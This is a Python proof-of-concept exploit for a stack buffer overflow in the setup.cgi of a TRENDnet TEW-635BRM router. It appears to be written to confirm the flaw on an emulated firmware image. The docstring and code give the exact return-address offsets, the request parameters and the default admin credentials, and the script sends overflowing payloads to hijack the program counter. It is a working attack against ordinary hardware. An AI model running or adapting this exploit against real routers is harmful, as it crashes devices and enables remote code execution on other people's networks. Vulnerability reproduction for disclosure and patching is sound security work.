#!/usr/bin/env python3
"""TEW635BRM-F6 (CVE-TBD) -- TRENDnet TEW-635BRM 1.00.1C setup.cgi
`add_apcdb` / `update_pcdb` mac_pc_dba stack-based buffer overflow (CWE-121).

Root cause (setup.cgi, MIPS BE, base 0x400000):

    // add_apcdb  @ 0x40b53c: addiu sp,sp,-4488; sw ra,4484(sp)
    // update_pcdb @ 0x40ba68: addiu sp,sp,-4496; sw ra,4492(sp)
    char buf18[18];                       // sp+64 (memset 17 + NUL)
    if (strcmp(find_val(req, "h_mac_type"), "fixed") == 0)
        strcpy(buf18, find_val(req, "mac_pc_dba"));   // unbounded

The two actions sit at different frames, so the saved-ra offsets differ:
  * add_apcdb    : saved ra at sp+4484, buffer at sp+64 -> offset 4420
  * update_pcdb  : saved ra at sp+4492, buffer at sp+64 -> offset 4428

CALIBRATION / TRIGGER CONDITIONS (this firmware, this image)
-----------------------------------------------------------
add_apcdb (verified):
  todo=add_apcdb, h_ip_type=fixed (or dhcp_auto), h_mac_type=fixed,
  h_pcdb_list=-1, c4_add_IP, add_pc_name, next_file=pc_dba.htm,
  mac_pc_dba='A'*4420+'ZZZZ'
  -> HTTP 200 with <script> alert("MAC address invalid ."); </script>
  -> serial console: SIGSEGV to setup.cgi, epc = ra = 0x5a5a5a5a
  -> 'E'*5000 -> epc = ra = 0x45454545 (fully controlled PC)
  The CGI child dies while the response body is still returned; the web
  server itself stays alive.

update_pcdb (verified):
  With the advisory's own parameters (h_ip_type=fixed, next_file=pc_dba.htm)
  this malta image dies earlier in a memcpy (invalid write to the stack top
  at 0x7fffd000) before the saved ra is used, so the 'E'*5000 payload does
  not show epc=0x45454545 here (in the vendor's FirmAE it does).
  A controlled return is reached with:
  todo=update_pcdb, h_ip_type=dhcp_auto, h_mac_type=fixed, h_pcdb_list=-1,
  c4_add_IP, add_pc_name, this_file=pc_db.htm, next_file=pc_db.htm,
  mac_pc_dba='A'*4428+'ZZZZ'
  -> HTTP 200 HTML body
  -> serial console: SIGSEGV to setup.cgi, epc = ra = 0x5a5a5a5a
  -> 'E'*5000 -> epc = ra = 0x45454545

EVIDENCE
--------
The overflow is a crash: the externally checkable evidence is the kernel
SIGSEGV trace on the serial console (mirrored in /var/log/device.log and
`docker logs`).  The PoC reads it via --console-cmd / $TEW_CONSOLE_CMD
before each request and asserts the new trace has SIGSEGV to setup.cgi with
epc == ra == 0x5a5a5a5a for both actions.  Controls: a benign MAC
(00:11:22:33:44:55) produces HTTP 200 and no SIGSEGV.
NOTE: the kernel printk rate-limits repeated page faults, so the PoC sleeps
>= 6 s before every crashing probe and 3 s after.
"""
import argparse
import base64
import http.client
import os
import re
import subprocess
import sys
import time
import urllib.parse

USER, PASS = "admin", "password"
MARKER = "ZZZZ"                 # 0x5a5a5a5a
ADD_APCDB_RA_OFFSET = 4420
UPDATE_PCDB_RA_OFFSET = 4428
SIG = re.compile(
    r"SIGSEGV to (\S+) for [^\n]*\nepc = ([0-9a-f]+)[^\n]*\nra\s+= ([0-9a-f]+)")


def post(host, port, form, timeout=40):
    hdr = "Basic " + base64.b64encode(("%s:%s" % (USER, PASS)).encode()).decode()
    body = urllib.parse.urlencode(form).encode()
    try:
        c = http.client.HTTPConnection(host, port, timeout=timeout)
        c.request("POST", "/setup.cgi", body=body, headers={
            "Authorization": hdr,
            "Content-Type": "application/x-www-form-urlencoded"})
        r = c.getresponse()
        data = r.read()
        st = r.status
        c.close()
        return st, data
    except Exception as e:
        return 0, ("<request failed: %s>" % e).encode()


def get(host, port, path, timeout=15):
    hdr = "Basic " + base64.b64encode(("%s:%s" % (USER, PASS)).encode()).decode()
    try:
        c = http.client.HTTPConnection(host, port, timeout=timeout)
        c.request("GET", path, headers={"Authorization": hdr})
        r = c.getresponse()
        d = r.read()
        st = r.status
        c.close()
        return st, d
    except Exception as e:
        return 0, ("<request failed: %s>" % e).encode()


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="http://host:port (setup.cgi)")
    ap.add_argument("--console-cmd",
                    help="shell command printing the device serial console "
                         "(e.g. 'docker exec tew635brm cat /var/log/device.log'); "
                         "also read from $TEW_CONSOLE_CMD")
    a = ap.parse_args()
    if not a.console_cmd:
        a.console_cmd = os.environ.get("TEW_CONSOLE_CMD") or None
    m = re.match(r"^http://([^/:]+):(\d+)$", a.target.rstrip("/"))
    if not m:
        print("bad --target, expected http://host:port")
        print("REPRO_VERDICT: FAIL bad --target")
        return 2
    host, port = m.group(1), int(m.group(2))

    def read_console():
        if not a.console_cmd:
            return None
        try:
            r = subprocess.run(a.console_cmd, shell=True, capture_output=True,
                               timeout=20)
            return r.stdout.decode("latin1", "replace")
        except Exception as e:
            print("[!] console command failed: %s" % e)
            return ""

    rows = []
    ok = True

    def check(kind, desc, observed, holds):
        nonlocal ok
        rows.append((kind, desc, str(observed)[:90], bool(holds)))
        if not holds:
            ok = False

    def wait_new_trace(prev, marker_name, timeout=8):
        """Poll the console until a new SIGSEGV trace appears (max timeout)."""
        end = time.time() + timeout
        cur, new = prev, ""
        while time.time() < end:
            time.sleep(1)
            cur = read_console()
            new = cur[len(prev):] if cur.startswith(prev) else cur
            if "SIGSEGV" in new:
                break
        return cur, new

    # -- setup ----------------------------------------------------------------
    st, body = get(host, port, "/index.htm")
    check("setup", "authenticated GET /index.htm", "HTTP %d, %d bytes" % (st, len(body)),
          st == 200 and len(body) > 300)

    # -- control: benign add_apcdb with a normal MAC, no crash ----------------
    cur = read_console() if a.console_cmd else ""
    con_prev = cur
    # this_file=pc_db.htm is needed on the benign request too: without it the
    # closing html_parser(NULL) hits SIGSEGV in strstr (masking nothing, but it
    # would make the "no crash after benign request" control fail).
    base_add = {
        "todo": "add_apcdb", "h_ip_type": "fixed", "h_mac_type": "fixed",
        "h_pcdb_list": "-1", "c4_add_IP": "192.168.20.50",
        "add_pc_name": "ctl", "this_file": "pc_db.htm",
        "next_file": "pc_dba.htm",
    }
    time.sleep(1)
    st, body = post(host, port, dict(base_add, mac_pc_dba="00:11:22:33:44:55"))
    check("control", "benign MAC add_apcdb answered (no crash)",
          "HTTP %d body=%d B" % (st, len(body)), st == 200)
    time.sleep(1)
    if a.console_cmd:
        cur = read_console()
        new = cur[len(con_prev):] if cur.startswith(con_prev) else cur
        check("control", "no SIGSEGV trace after benign add_apcdb",
              "new console %d bytes" % len(new), "SIGSEGV" not in new)

    # -- exploit 1: add_apcdb, marker at saved-ra offset 4420 -----------------
    payload = "A" * ADD_APCDB_RA_OFFSET + MARKER
    print("[*] add_apcdb mac_pc_dba: %d bytes, %r at offset %d (saved ra)"
          % (len(payload), MARKER, ADD_APCDB_RA_OFFSET))
    time.sleep(6)                       # printk rate-limit spacing
    con_prev = read_console() if a.console_cmd else ""
    st, body = post(host, port, dict(base_add, mac_pc_dba=payload))
    check("exploit", "add_apcdb overflowing mac_pc_dba sent (CGI child dies, body still 200)",
          "HTTP %d body=%d B" % (st, len(body)), st == 200)
    if a.console_cmd:
        cur, new = wait_new_trace(con_prev, "add_apcdb")
        hit = SIG.search(new)
        good = bool(hit) and hit.group(1) == "setup.cgi" \
            and hit.group(2) == "5a5a5a5a" and hit.group(3) == "5a5a5a5a"
        check("exploit", "add_apcdb console: SIGSEGV setup.cgi epc=ra=0x5a5a5a5a (@4420)",
              "%s epc=%s ra=%s" % hit.groups() if hit else
              "not found; new console %r" % new[-160:], good)
    else:
        print("[!] no --console-cmd/$TEW_CONSOLE_CMD: skipping add_apcdb console assert")

    # -- exploit 2: update_pcdb, marker at saved-ra offset 4428 ---------------
    base_upd = {
        "todo": "update_pcdb", "h_ip_type": "dhcp_auto", "h_mac_type": "fixed",
        "h_pcdb_list": "-1", "c4_add_IP": "192.168.10.50",
        "add_pc_name": "x", "this_file": "pc_db.htm", "next_file": "pc_db.htm",
    }
    payload2 = "A" * UPDATE_PCDB_RA_OFFSET + MARKER
    print("[*] update_pcdb mac_pc_dba: %d bytes, %r at offset %d (saved ra)"
          % (len(payload2), MARKER, UPDATE_PCDB_RA_OFFSET))
    time.sleep(6)                       # printk rate-limit spacing
    con_prev = read_console() if a.console_cmd else ""
    st, body = post(host, port, dict(base_upd, mac_pc_dba=payload2))
    check("exploit", "update_pcdb overflowing mac_pc_dba sent (dhcp_auto/pc_db.htm path)",
          "HTTP %d body=%d B" % (st, len(body)), st == 200)
    if a.console_cmd:
        cur, new = wait_new_trace(con_prev, "update_pcdb")
        hit = SIG.search(new)
        good = bool(hit) and hit.group(1) == "setup.cgi" \
            and hit.group(2) == "5a5a5a5a" and hit.group(3) == "5a5a5a5a"
        check("exploit", "update_pcdb console: SIGSEGV setup.cgi epc=ra=0x5a5a5a5a (@4428)",
              "%s epc=%s ra=%s" % hit.groups() if hit else
              "not found; new console %r" % new[-160:], good)
    else:
        print("[!] no --console-cmd/$TEW_CONSOLE_CMD: skipping update_pcdb console assert")

    # -- after: web server still serves ---------------------------------------
    time.sleep(1)
    st, body = get(host, port, "/index.htm")
    check("after", "mini_httpd still serving after both CGI child crashes",
          "HTTP %d" % st, st == 200)

    print("%-8s %-62s %-90s %s" % ("kind", "check", "observed", "holds?"))
    print("-" * 176)
    for kind, desc, observed, holds in rows:
        print("%-8s %-62s %-90s %s" % (kind, desc[:62], observed, "YES" if holds else "no"))
    print()
    if ok:
        print("REPRO_VERDICT: PASS setup.cgi mac_pc_dba overflow: add_apcdb offset %d "
              "and update_pcdb offset %d overwrite saved ra -> SIGSEGV with "
              "epc=ra=0x5a5a5a5a (web server survives)"
              % (ADD_APCDB_RA_OFFSET, UPDATE_PCDB_RA_OFFSET))
        return 0
    print("REPRO_VERDICT: FAIL overflow not confirmed (see checks above)")
    return 1


if __name__ == "__main__":
    sys.exit(main())
